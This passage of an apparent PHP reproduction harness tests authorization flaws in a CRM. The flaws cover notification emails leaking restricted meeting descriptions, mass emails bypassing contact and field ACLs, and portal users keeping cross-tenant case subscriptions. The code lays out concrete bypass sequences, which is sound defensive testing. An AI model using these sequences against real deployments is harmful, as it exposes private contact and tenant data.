            $authMeeting->getId(),
            $fieldAclMeeting->getId(),
            $revokedMeeting->getId(),
            $deactivatedMeeting->getId(),
        ];

        $pendingAssignmentJobs = $em->getRDBRepositoryByClass(JobEntity::class)
            ->where([
                'className' => NotifyAboutAssignment::class,
                'queue' => QueueName::E0,
                'status' => JobStatus::PENDING,
            ])
            ->order('number', 'ASC')
            ->find();

        foreach ($pendingAssignmentJobs as $job) {
            $jobData = $job->getData();
            $entityType = is_string($jobData->entityType ?? null) ? $jobData->entityType : '';
            $eid = is_string($jobData->entityId ?? null) ? $jobData->entityId : '';
            if ($entityType === Meeting::ENTITY_TYPE && in_array($eid, $targetMeetingIds, true)) {
                $queuedJobIds[] = $job->getId();
            }
        }
        $queuedJobsValid = count($queuedJobIds) === 4;

        // Deactivate user 4 and revoke user 3's Meeting read ACL before jobs execute.
        $deactivatedUser->set(User::FIELD_IS_ACTIVE, false);
        $em->saveEntity($deactivatedUser);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($deactivatedUser);

        reproUpdateUserRoleData($setupApp, $revokedUser, 'repro_bug23_revoked', [
            Meeting::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
            ],
        ]);

        /** @var AclManager $aclManager */
        $aclManager = $setupApp->getContainer()->getByClass(AclManager::class);
        /** @var User $fieldAclUserFetched */
        $fieldAclUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($fieldAclUser->getId());
        /** @var User $revokedUserFetched */
        $revokedUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($revokedUser->getId());
        $fieldAclForbidden = in_array(
            'description',
            $aclManager->getScopeForbiddenFieldList($fieldAclUserFetched, Meeting::ENTITY_TYPE),
            true,
        );
        $revokedCanRead = $aclManager->checkEntityRead($revokedUserFetched, $revokedMeeting);

        $capture = reproCreateSmtpCapture($applicationParams);
        $cronApp = new Application($capture['params']);
        $cronApp->setupSystemUser();

        /** @var EntityManager $cronEm */
        $cronEm = $cronApp->getContainer()->getByClass(EntityManager::class);
        /** @var JobRunner $jobRunner */
        $jobRunner = $cronApp->getInjectableFactory()->create(JobRunner::class);
        foreach ($queuedJobIds as $queuedJobId) {
            /** @var ?JobEntity $jobEntity */
            $jobEntity = $cronEm->getRDBRepositoryByClass(JobEntity::class)->getById($queuedJobId);
            if ($jobEntity === null) {
                throw new RuntimeException("BUG-23 setup failed: queued NotifyAboutAssignment Job {$queuedJobId} not found.");
            }
            $jobRunner->runThrowingException($jobEntity);
            /** @var ?JobEntity $jobAfter */
            $jobAfter = $cronEm->getRDBRepositoryByClass(JobEntity::class)->getById($queuedJobId);
            if ($jobAfter === null || $jobAfter->getStatus() !== JobStatus::SUCCESS) {
                throw new RuntimeException(sprintf(
                    'BUG-23 failed: NotifyAboutAssignment Job %s status=%s (expected Success).',
                    $queuedJobId,
                    $jobAfter?->getStatus() ?? 'missing',
                ));
            }
        }

        $deliveries = ($capture['getDeliveries'])();
        $hasToken = static function (string $emailAddr, string $token) use ($deliveries): bool {
            foreach ($deliveries as $mail) {
                if (!in_array($emailAddr, $mail['to'], true)) {
                    continue;
                }
                if (
                    str_contains($mail['subject'], $token)
                    || str_contains($mail['htmlBody'], $token)
                    || str_contains($mail['textBody'], $token)
                ) {
                    return true;
                }
            }

            return false;
        };

        $authControlPassed = $hasToken($authEmail, 'BUG23_CTRL_MEETING')
            && $hasToken($authEmail, 'BUG23_CTRL_VISIBLE_DESC');
        $fieldAclReceivedNotice = $hasToken($fieldAclEmail, 'BUG23_FIELDACL_MEETING');
        $fieldAclDescLeaked = $hasToken($fieldAclEmail, 'BUG23_FIELDACL_SECRET_DESC');
        $revokedLeaked = $hasToken($revokedEmail, 'BUG23_REVOKED_MEETING')
            || $hasToken($revokedEmail, 'BUG23_REVOKED_SECRET_DESC');
        $deactivatedLeaked = $hasToken($deactivatedEmail, 'BUG23_DEACTIVATED_MEETING')
            || $hasToken($deactivatedEmail, 'BUG23_DEACTIVATED_SECRET_DESC');
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $queuedJobIds): void {
                if ($queuedJobIds !== []) {
                    $quoted = implode("','", $queuedJobIds);
                    $em->getSqlExecutor()->execute("DELETE FROM job WHERE id IN ('{$quoted}')");
                }
            },
            $restoreSmtp,
        );
    }

    if (!$queuedJobsValid || !$authControlPassed || !$fieldAclForbidden || $revokedCanRead) {
        $status = 'ERROR';
    } elseif ($fieldAclDescLeaked || $revokedLeaked || $deactivatedLeaked) {
        $status = 'REPRODUCED';
    } elseif ($fieldAclReceivedNotice) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_23_ID,
        'status' => $status,
        'expected' => 'Active user receives Meeting assignment email with visible description (positive control); '
            . 'active user with Meeting.description read=no receives notice WITHOUT forbidden description; '
            . 'revoked-read and deactivated users receive no email.',
        'actual' => sprintf(
            'queuedJobs=%d, authControl=%s, fieldAclForbidden=%s, revokedCanRead=%s; '
            . 'fieldAcl[notice=%s, descLeaked=%s], revokedLeaked=%s, deactivatedLeaked=%s.',
            count($queuedJobIds),
            $authControlPassed ? 'YES' : 'NO',
            $fieldAclForbidden ? 'true' : 'false',
            $revokedCanRead ? 'true' : 'false',
            $fieldAclReceivedNotice ? 'YES' : 'NO',
            $fieldAclDescLeaked ? 'YES' : 'NO',
            $revokedLeaked ? 'YES' : 'NO',
            $deactivatedLeaked ? 'YES' : 'NO',
        ),
        'evidence' => [
            'queuedJobsValid' => $queuedJobsValid,
            'authControlPassed' => $authControlPassed,
            'fieldAclForbidden' => $fieldAclForbidden,
            'revokedCanRead' => $revokedCanRead,
            'fieldAclReceivedNotice' => $fieldAclReceivedNotice,
            'fieldAclDescLeaked' => $fieldAclDescLeaked,
            'revokedLeaked' => $revokedLeaked,
            'deactivatedLeaked' => $deactivatedLeaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-24: ProcessMassEmail (QueueCreator + SendingProcessor) ignores MassEmail.createdBy
 * active status and ACLs, and hardcodes TemplateParams::withApplyAcl(false), allowing a
 * low-privilege user (or deactivated creator) to exfiltrate unreadable Contacts and
 * field-level read=no attributes via MassEmail outbound and stored emails.
 *
 * @return array<string, mixed>
 */
function runBug24MassEmailAclBypassAndForbiddenFieldExfil(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_24_ID];
    $password = 'Bug24Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $restoreSmtp = reproEnableTempSystemSmtp($setupApp, 'bug24-system@example.com');

    $massEmailIds = [];
    try {
        $campaign = $em->createEntity(Campaign::ENTITY_TYPE, [
            'name' => 'BUG24 Shared Campaign',
            'status' => Campaign::STATUS_ACTIVE,
            'type' => Campaign::TYPE_EMAIL,
        ]);

        $emailTemplate = $em->createEntity(EmailTemplate::ENTITY_TYPE, [
            'name' => 'BUG24 Template',
            'subject' => 'BUG24 {Contact.firstName} {Contact.lastName}',
            'body' => '<p>Name: {Contact.name} | Secret: {Contact.description}</p>',
            'isHtml' => true,
        ]);

        $createTarget = static function (
            string $first,
            string $last,
            string $emailAddr,
            string $descToken,
        ) use ($em): array {
            /** @var Contact $contact */
            $contact = $em->createEntity(Contact::ENTITY_TYPE, [
                'firstName' => $first,
                'lastName' => $last,
                'emailAddress' => $emailAddr,
                'description' => $descToken,
            ]);
            /** @var TargetList $tl */
            $tl = $em->createEntity(TargetList::ENTITY_TYPE, [
                'name' => 'BUG24 TL ' . $last,
                'contactsIds' => [$contact->getId()],
            ]);

            return [$contact, $tl];
        };

        $ctrlToken = 'BUG24_CTRL_PUBLIC_DESC';
        $noContactToken = 'BUG24_SECRET_NO_CONTACT_TOKEN';
        $revokedContactToken = 'BUG24_SECRET_REVOKED_POST_SCHEDULE_TOKEN';
        $fieldAclToken = 'BUG24_FORBIDDEN_FIELD_TOKEN';
        $inactiveToken = 'BUG24_DEACTIVATED_CREATOR_TOKEN';

        [, $ctrlTl] = $createTarget('Ctrl', 'Target', 'bug24-ctrl@example.com', $ctrlToken);
        [$secretContact, $secretTl] = $createTarget('Secret', 'NoRead', 'bug24-secret@example.com', $noContactToken);
        [$revokedContact, $revokedTl] = $createTarget('Revoked', 'PostSched', 'bug24-revoked@example.com', $revokedContactToken);
        [$fieldSecretContact, $fieldSecretTl] = $createTarget('Field', 'Hidden', 'bug24-field@example.com', $fieldAclToken);
        [, $inactiveTl] = $createTarget('Inactive', 'Creator', 'bug24-inactive@example.com', $inactiveToken);

        $baseMarketingRole = [
            Campaign::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_ALL,
            ],
            TargetList::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
            EmailTemplate::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
            Email::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ];

        reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug24_ctrl',
            $password,
            array_merge($baseMarketingRole, [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                ],
            ]),
        );

        $noContactUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug24_nocontact',
            $password,
            array_merge($baseMarketingRole, [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_NO,
                ],
            ]),
        );

        $fieldAclUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug24_fieldacl',
            $password,
            array_merge($baseMarketingRole, [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                ],
            ]),
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Contact::ENTITY_TYPE => (object) [
                        'description' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                ],
            ],
        );

        $revokedContactUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug24_revoked',
            $password,
            array_merge($baseMarketingRole, [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                ],
            ]),
        );

        $inactiveCreator = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug24_inactive',
            $password,
            array_merge($baseMarketingRole, [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                ],
            ]),
        );

        $pastStartAt = (new DateTimeImmutable('-5 minutes', new DateTimeZone('UTC')))->format('Y-m-d H:i:s');

        $createMassEmail = static function (
            string $userName,
            string $name,
            string $targetListId,
        ) use ($applicationParams, $password, $campaign, $emailTemplate, $pastStartAt): MassEmail {
            $userApp = reproBootAuthenticatedApp($applicationParams, $userName, $password);
            /** @var ServiceContainer $services */
            $services = $userApp->getContainer()->get('recordServiceContainer');
            /** @var MassEmail $me */
            $me = $services->get(MassEmail::ENTITY_TYPE)->create((object) [
                'name' => $name,
                'status' => MassEmail::STATUS_PENDING,
                'startAt' => $pastStartAt,
                'campaignId' => $campaign->getId(),
                'emailTemplateId' => $emailTemplate->getId(),
                'targetListsIds' => [$targetListId],
                'storeSentEmails' => true,
                'fromAddress' => 'bug24-system@example.com',
                'fromName' => 'BUG24 Marketing',
            ], CreateParams::create())->getEntity();

            return $me;
        };

        $ctrlMe = $createMassEmail('repro_bug24_ctrl', 'BUG24 Ctrl ME', $ctrlTl->getId());
        $noContactCreateForbidden = false;
        $noContactMe = null;
        try {
            $noContactMe = $createMassEmail('repro_bug24_nocontact', 'BUG24 NoContact ME', $secretTl->getId());
        } catch (Forbidden) {
            $noContactCreateForbidden = true;
        }
        $revokedContactMe = $createMassEmail('repro_bug24_revoked', 'BUG24 RevokedPostSched ME', $revokedTl->getId());
        $fieldAclMe = $createMassEmail('repro_bug24_fieldacl', 'BUG24 FieldAcl ME', $fieldSecretTl->getId());
        $inactiveMe = $createMassEmail('repro_bug24_inactive', 'BUG24 Inactive ME', $inactiveTl->getId());

        // Pre-queued In Process scenarios (exercises SendingProcessor independently of QueueCreator):
        // create real Pending email_queue_item rows while creators are still authorized/active, THEN revoke/deactivate.
        $preQueuedRevokedToken = 'BUG24_PREQUEUED_REVOKED_SECRET';
        $preQueuedInactiveToken = 'BUG24_PREQUEUED_INACTIVE_SECRET';
        $preQueuedRevokedContact = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'PreQueued',
            'lastName' => 'RevokedTarget',
            'emailAddress' => 'bug24-preq-revoked@example.com',
            'description' => $preQueuedRevokedToken,
        ]);
        $preQueuedInactiveContact = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'PreQueued',
            'lastName' => 'InactiveTarget',
            'emailAddress' => 'bug24-preq-inactive@example.com',
            'description' => $preQueuedInactiveToken,
        ]);
        $preQueuedRevokedTl = $em->createEntity(TargetList::ENTITY_TYPE, ['name' => 'BUG24 PreQ Revoked TL']);
        $em->getRDBRepository(TargetList::ENTITY_TYPE)->getRelation($preQueuedRevokedTl, 'contacts')->relate($preQueuedRevokedContact);
        $preQueuedInactiveTl = $em->createEntity(TargetList::ENTITY_TYPE, ['name' => 'BUG24 PreQ Inactive TL']);
        $em->getRDBRepository(TargetList::ENTITY_TYPE)->getRelation($preQueuedInactiveTl, 'contacts')->relate($preQueuedInactiveContact);

        $preQueuedRevokedMe = $createMassEmail('repro_bug24_revoked', 'BUG24 PreQ Revoked ME', $preQueuedRevokedTl->getId());
        $preQueuedInactiveMe = $createMassEmail('repro_bug24_inactive', 'BUG24 PreQ Inactive ME', $preQueuedInactiveTl->getId());

        $massEmailIds = [
            $ctrlMe->getId(),
            $revokedContactMe->getId(),
            $fieldAclMe->getId(),
            $inactiveMe->getId(),
            $preQueuedRevokedMe->getId(),
            $preQueuedInactiveMe->getId(),
        ];
        if ($noContactMe !== null) {
            $massEmailIds[] = $noContactMe->getId();
        }

        // Prime email_queue_item rows for the two pre-queued MassEmails BEFORE revoking/deactivating creators.
        $primeApp = new Application($applicationParams);
        $primeApp->setupSystemUser();
        /** @var MassEmailQueueCreator $queueCreator */
        $queueCreator = $primeApp->getInjectableFactory()->create(MassEmailQueueCreator::class);
        $queueCreator->create($preQueuedRevokedMe);
        $queueCreator->create($preQueuedInactiveMe);

        $countQueueByStatus = static function (?MassEmail $me, string $qStatus) use ($em): int {
            if ($me === null) {
                return 0;
            }
            $st = $em->getPDO()->prepare(
                'SELECT COUNT(*) FROM email_queue_item WHERE mass_email_id = ? AND status = ? AND deleted = 0'
            );
            $st->execute([$me->getId(), $qStatus]);
            $raw = $st->fetchColumn();

            return $raw !== false ? (int) $raw : -1;
        };
        $preQueuedRevokedPrimed = $countQueueByStatus($preQueuedRevokedMe, 'Pending') === 1;
        $preQueuedInactivePrimed = $countQueueByStatus($preQueuedInactiveMe, 'Pending') === 1;

        // Revoke Contact read AFTER scheduling/queuing and deactivate creator 5 before ProcessMassEmail runs.
        reproUpdateUserRoleData($setupApp, $revokedContactUser, 'repro_bug24_revoked', array_merge($baseMarketingRole, [
            Contact::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
            ],
        ]));
        $inactiveCreator->set(User::FIELD_IS_ACTIVE, false);
        $em->saveEntity($inactiveCreator);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($inactiveCreator);

        /** @var AclManager $aclManager */
        $aclManager = $setupApp->getContainer()->getByClass(AclManager::class);
        /** @var User $noContactUserFetched */
        $noContactUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($noContactUser->getId());
        /** @var User $revokedContactUserFetched */
        $revokedContactUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($revokedContactUser->getId());
        /** @var User $fieldAclUserFetched */
        $fieldAclUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($fieldAclUser->getId());
        $noContactCanRead = $aclManager->checkEntityRead($noContactUserFetched, $secretContact);
        $revokedContactCanRead = $aclManager->checkEntityRead($revokedContactUserFetched, $revokedContact);
        $fieldAclCanRead = $aclManager->checkEntityRead($fieldAclUserFetched, $fieldSecretContact);
        $fieldAclDescForbidden = in_array(
            'description',
            $aclManager->getScopeForbiddenFieldList($fieldAclUserFetched, Contact::ENTITY_TYPE),
            true,
        );
        $sanityAclOk = !$noContactCanRead
            && !$revokedContactCanRead
            && $fieldAclCanRead
            && $fieldAclDescForbidden
            && $preQueuedRevokedPrimed
            && $preQueuedInactivePrimed;

        $capture = reproCreateSmtpCapture($applicationParams);
        $cronApp = new Application($capture['params']);
        $cronApp->setupSystemUser();

        /** @var ProcessMassEmail $job */
        $job = $cronApp->getInjectableFactory()->create(ProcessMassEmail::class);
        $job->run();

        $deliveries = ($capture['getDeliveries'])();
        $hasAnyOutboundTo = static function (string $toAddr) use ($deliveries): bool {
            foreach ($deliveries as $mail) {
                if (in_array($toAddr, $mail['to'], true)) {
                    return true;
                }
            }

            return false;
        };
        $hasOutboundToken = static function (string $toAddr, string $token) use ($deliveries): bool {
            foreach ($deliveries as $mail) {
                if (!in_array($toAddr, $mail['to'], true)) {
                    continue;
                }
                if (
                    str_contains($mail['subject'], $token)
                    || str_contains($mail['htmlBody'], $token)
                    || str_contains($mail['textBody'], $token)
                ) {
                    return true;
                }
            }

            return false;
        };

        $storedBodies = $em->getSqlExecutor()
            ->execute("SELECT body FROM email WHERE deleted = 0 AND body LIKE '%BUG24_%'")
            ->fetchAll(\PDO::FETCH_COLUMN);
        $allStoredBodyText = implode("\n", array_map(static fn (mixed $v): string => (string) $v, $storedBodies));

        $noContactQueueSent = $countQueueByStatus($noContactMe, 'Sent');
        $revokedContactQueueSent = $countQueueByStatus($revokedContactMe, 'Sent');
        $inactiveQueueSent = $countQueueByStatus($inactiveMe, 'Sent');
        $preQueuedRevokedQueueSent = $countQueueByStatus($preQueuedRevokedMe, 'Sent');
        $preQueuedInactiveQueueSent = $countQueueByStatus($preQueuedInactiveMe, 'Sent');
        $queueCountsOk = $noContactQueueSent >= 0
            && $revokedContactQueueSent >= 0
            && $inactiveQueueSent >= 0
            && $preQueuedRevokedQueueSent >= 0
            && $preQueuedInactiveQueueSent >= 0;

        $ctrlDelivered = $hasOutboundToken('bug24-ctrl@example.com', $ctrlToken);
        $noContactAnyOutbound = $hasAnyOutboundTo('bug24-secret@example.com');
        $noContactOutboundLeaked = $noContactAnyOutbound
            || $hasOutboundToken('bug24-secret@example.com', $noContactToken)
            || $noContactQueueSent > 0;
        $noContactStoredLeaked = str_contains($allStoredBodyText, $noContactToken);
        $revokedContactAnyOutbound = $hasAnyOutboundTo('bug24-revoked@example.com');
        $revokedContactOutboundLeaked = $revokedContactAnyOutbound
            || $hasOutboundToken('bug24-revoked@example.com', $revokedContactToken)
            || $revokedContactQueueSent > 0;
        $revokedContactStoredLeaked = str_contains($allStoredBodyText, $revokedContactToken);
        $fieldAclDelivered = $hasOutboundToken('bug24-field@example.com', 'Field Hidden');
        $fieldAclOutboundLeaked = $hasOutboundToken('bug24-field@example.com', $fieldAclToken);
        $fieldAclStoredLeaked = str_contains($allStoredBodyText, $fieldAclToken);
        $inactiveCreatorSent = $hasAnyOutboundTo('bug24-inactive@example.com')
            || $hasOutboundToken('bug24-inactive@example.com', $inactiveToken)
            || $inactiveQueueSent > 0;
        $preQueuedRevokedLeaked = $hasAnyOutboundTo('bug24-preq-revoked@example.com')
            || $hasOutboundToken('bug24-preq-revoked@example.com', $preQueuedRevokedToken)
            || $preQueuedRevokedQueueSent > 0
            || str_contains($allStoredBodyText, $preQueuedRevokedToken);
        $preQueuedInactiveLeaked = $hasAnyOutboundTo('bug24-preq-inactive@example.com')
            || $hasOutboundToken('bug24-preq-inactive@example.com', $preQueuedInactiveToken)
            || $preQueuedInactiveQueueSent > 0
            || str_contains($allStoredBodyText, $preQueuedInactiveToken);
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $massEmailIds): void {
                if ($massEmailIds !== []) {
                    $quoted = implode("','", $massEmailIds);
                    $em->getSqlExecutor()->execute(
                        "UPDATE mass_email SET status = 'Draft' WHERE id IN ('{$quoted}') AND status IN ('Pending', 'In Process')"
                    );
                }
            },
            $restoreSmtp,
        );
    }

    if (!$sanityAclOk || !$ctrlDelivered || !$queueCountsOk) {
        $status = 'ERROR';
    } elseif (
        $noContactOutboundLeaked
        || $noContactStoredLeaked
        || $revokedContactOutboundLeaked
        || $revokedContactStoredLeaked
        || $fieldAclOutboundLeaked
        || $fieldAclStoredLeaked
        || $inactiveCreatorSent
        || $preQueuedRevokedLeaked
        || $preQueuedInactiveLeaked
    ) {
        $status = 'REPRODUCED';
    } elseif ($fieldAclDelivered) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_24_ID,
        'status' => $status,
        'expected' => 'Active authorized marketer sends MassEmail with Contact description (positive control); '
            . 'Contact.description read=no user delivers redacted MassEmail WITHOUT forbidden description; '
            . 'Contact read=no, post-schedule revoked-Contact, deactivated creator, AND pre-queued In Process '
            . 'revoked/deactivated MassEmails send 0 emails and store 0 leaked payloads.',
        'actual' => sprintf(
            'sanityAclOk=%s (preQPrimed=%s/%s), ctrlDelivered=%s; noContact[createForbidden=%s, out=%s, queueSent=%d, stored=%s]; '
            . 'revokedPostSched[out=%s, queueSent=%d, stored=%s]; '
            . 'fieldAcl[delivered=%s, outLeak=%s, storedLeak=%s]; inactiveCreator[sent=%s, queueSent=%d]; '
            . 'preQueued[revLeak=%s(q=%d), inactLeak=%s(q=%d)].',
            $sanityAclOk ? 'YES' : 'NO',
            $preQueuedRevokedPrimed ? 'YES' : 'NO',
            $preQueuedInactivePrimed ? 'YES' : 'NO',
            $ctrlDelivered ? 'YES' : 'NO',
            $noContactCreateForbidden ? 'YES' : 'NO',
            $noContactOutboundLeaked ? 'YES' : 'NO',
            $noContactQueueSent,
            $noContactStoredLeaked ? 'YES' : 'NO',
            $revokedContactOutboundLeaked ? 'YES' : 'NO',
            $revokedContactQueueSent,
            $revokedContactStoredLeaked ? 'YES' : 'NO',
            $fieldAclDelivered ? 'YES' : 'NO',
            $fieldAclOutboundLeaked ? 'YES' : 'NO',
            $fieldAclStoredLeaked ? 'YES' : 'NO',
            $inactiveCreatorSent ? 'YES' : 'NO',
            $inactiveQueueSent,
            $preQueuedRevokedLeaked ? 'YES' : 'NO',
            $preQueuedRevokedQueueSent,
            $preQueuedInactiveLeaked ? 'YES' : 'NO',
            $preQueuedInactiveQueueSent,
        ),
        'evidence' => [
            'sanityAclOk' => $sanityAclOk,
            'ctrlDelivered' => $ctrlDelivered,
            'noContactCreateForbidden' => $noContactCreateForbidden,
            'noContactAnyOutbound' => $noContactAnyOutbound,
            'noContactQueueSent' => $noContactQueueSent,
            'noContactOutboundLeaked' => $noContactOutboundLeaked,
            'noContactStoredLeaked' => $noContactStoredLeaked,
            'revokedContactAnyOutbound' => $revokedContactAnyOutbound,
            'revokedContactQueueSent' => $revokedContactQueueSent,
            'revokedContactOutboundLeaked' => $revokedContactOutboundLeaked,
            'revokedContactStoredLeaked' => $revokedContactStoredLeaked,
            'fieldAclDelivered' => $fieldAclDelivered,
            'fieldAclOutboundLeaked' => $fieldAclOutboundLeaked,
            'fieldAclStoredLeaked' => $fieldAclStoredLeaked,
            'inactiveQueueSent' => $inactiveQueueSent,
            'inactiveCreatorSent' => $inactiveCreatorSent,
            'preQueuedRevokedPrimed' => $preQueuedRevokedPrimed,
            'preQueuedInactivePrimed' => $preQueuedInactivePrimed,
            'preQueuedRevokedQueueSent' => $preQueuedRevokedQueueSent,
            'preQueuedInactiveQueueSent' => $preQueuedInactiveQueueSent,
            'preQueuedRevokedLeaked' => $preQueuedRevokedLeaked,
            'preQueuedInactiveLeaked' => $preQueuedInactiveLeaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-25: ControlFollowers explicitly skips portal users (`if ($user->isPortal()) continue;`),
 * leaving a Portal user subscribed to a Case after reassignment to another tenant Account
 * so subsequent tenant Notes generate cross-tenant Notifications for the old Portal user;
 * AND `Stream\HookProcessor::afterSaveStreamNotNew2()` fails to schedule `ControlFollowers`
 * when only `Case.isInternal` is toggled from false to true.
 *
 * @return array<string, mixed>
 */
function runBug25ControlFollowersPortalSkipCrossTenantLeak(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_25_ID];
    $password = 'Bug25Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $passwordHash = new PasswordHash($config);

    $accountA = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG25 Tenant Alpha']);
    $accountB = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG25 Tenant Beta']);
    $contactA = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug25',
        'lastName' => 'PortalContactA',
        'accountId' => $accountA->getId(),
    ]);
    $contactB = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug25',
        'lastName' => 'PortalContactB',
        'accountId' => $accountB->getId(),
    ]);

    $portalRole = $em->createEntity(PortalRole::ENTITY_TYPE, [
        'name' => 'repro_bug25_portal_role',
        'data' => (object) [
            CaseObj::ENTITY_TYPE => (object) [
                Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
                Table::ACTION_STREAM => PortalTable::LEVEL_ACCOUNT,
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ],
    ]);

    $portal = $em->createEntity(Portal::ENTITY_TYPE, [
        'name' => 'BUG25 Portal',
        'isActive' => true,
        'customId' => 'bug25portal',
        'portalRolesIds' => [$portalRole->getId()],
    ]);

    /** @var User $portalUser */
    $portalUser = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug25_portal_user',
        'firstName' => 'Bug25',
        'lastName' => 'PortalUserA',
        User::FIELD_PASSWORD => $passwordHash->hash($password),
        User::FIELD_TYPE => User::TYPE_PORTAL,
        User::FIELD_IS_ACTIVE => true,
        'contactId' => $contactA->getId(),
        'accountsIds' => [$accountA->getId()],
        'portalsIds' => [$portal->getId()],
        'portalRolesIds' => [$portalRole->getId()],
    ]);

    // Positive-control Portal user belonging to Tenant Beta (Account B): MUST stay subscribed
    // after ControlFollowers::run() so a naive fix that drops `if ($user->isPortal()) continue;`
    // without using UserAclManagerProvider cannot falsely report FIXED.
    /** @var User $portalUserB */
    $portalUserB = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug25_portal_user_b',
        'firstName' => 'Bug25',
        'lastName' => 'PortalUserB',
        User::FIELD_PASSWORD => $passwordHash->hash($password),
        User::FIELD_TYPE => User::TYPE_PORTAL,
        User::FIELD_IS_ACTIVE => true,
        'contactId' => $contactB->getId(),
        'accountsIds' => [$accountB->getId()],
        'portalsIds' => [$portal->getId()],
        'portalRolesIds' => [$portalRole->getId()],
    ]);

    $teamA = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG25 Team A']);
    $teamB = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG25 Team B']);

    $internalUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug25_internal', $password, [
        CaseObj::ENTITY_TYPE => [
            Table::ACTION_READ => Table::LEVEL_TEAM,
            Table::ACTION_STREAM => Table::LEVEL_TEAM,
        ],
    ]);
    $internalUser->set('teamsIds', [$teamA->getId()]);
    $em->saveEntity($internalUser);
    $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($internalUser);

    $case = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG25 Cross-Tenant Case',
        'accountId' => $accountA->getId(),
        'teamsIds' => [$teamA->getId()],
        'isInternal' => false,
    ]);
    $caseId = $case->getId();
    $betaNoteId = null;

    try {
        // Check pre-reassignment stream access & subscribe Tenant Alpha users via real StreamService.
        $beforeApp = new Application($applicationParams);
        $beforeApp->setupSystemUser();
        /** @var EntityManager $beforeEm */
        $beforeEm = $beforeApp->getContainer()->getByClass(EntityManager::class);
        /** @var UserAclManagerProvider $beforeAclProvider */
        $beforeAclProvider = $beforeApp->getInjectableFactory()->create(UserAclManagerProvider::class);
        /** @var StreamService $beforeStream */
        $beforeStream = $beforeApp->getInjectableFactory()->create(StreamService::class);

        /** @var User $portalUserBefore */
        $portalUserBefore = $beforeEm->getRDBRepositoryByClass(User::class)->getById($portalUser->getId());
        /** @var User $internalUserBefore */
        $internalUserBefore = $beforeEm->getRDBRepositoryByClass(User::class)->getById($internalUser->getId());
        $caseBefore = $beforeEm->getEntityById(CaseObj::ENTITY_TYPE, $caseId);
        if ($caseBefore === null) {
            throw new RuntimeException("BUG-25 setup failed: Case {$caseId} not found.");
        }

        $portalCanStreamBefore = $beforeAclProvider->get($portalUserBefore)->checkEntityStream($portalUserBefore, $caseBefore);
        $internalCanStreamBefore = $beforeAclProvider->get($internalUserBefore)->checkEntityStream($internalUserBefore, $caseBefore);

        $beforeStream->followEntity($caseBefore, $portalUser->getId(), false);
        $beforeStream->followEntity($caseBefore, $internalUser->getId(), false);

        $portalFollowedBefore = $beforeStream->checkIsFollowed($caseBefore, $portalUser->getId());
        $internalFollowedBefore = $beforeStream->checkIsFollowed($caseBefore, $internalUser->getId());

        // Reassign Case from Tenant Alpha / Team A -> Tenant Beta / Team B.
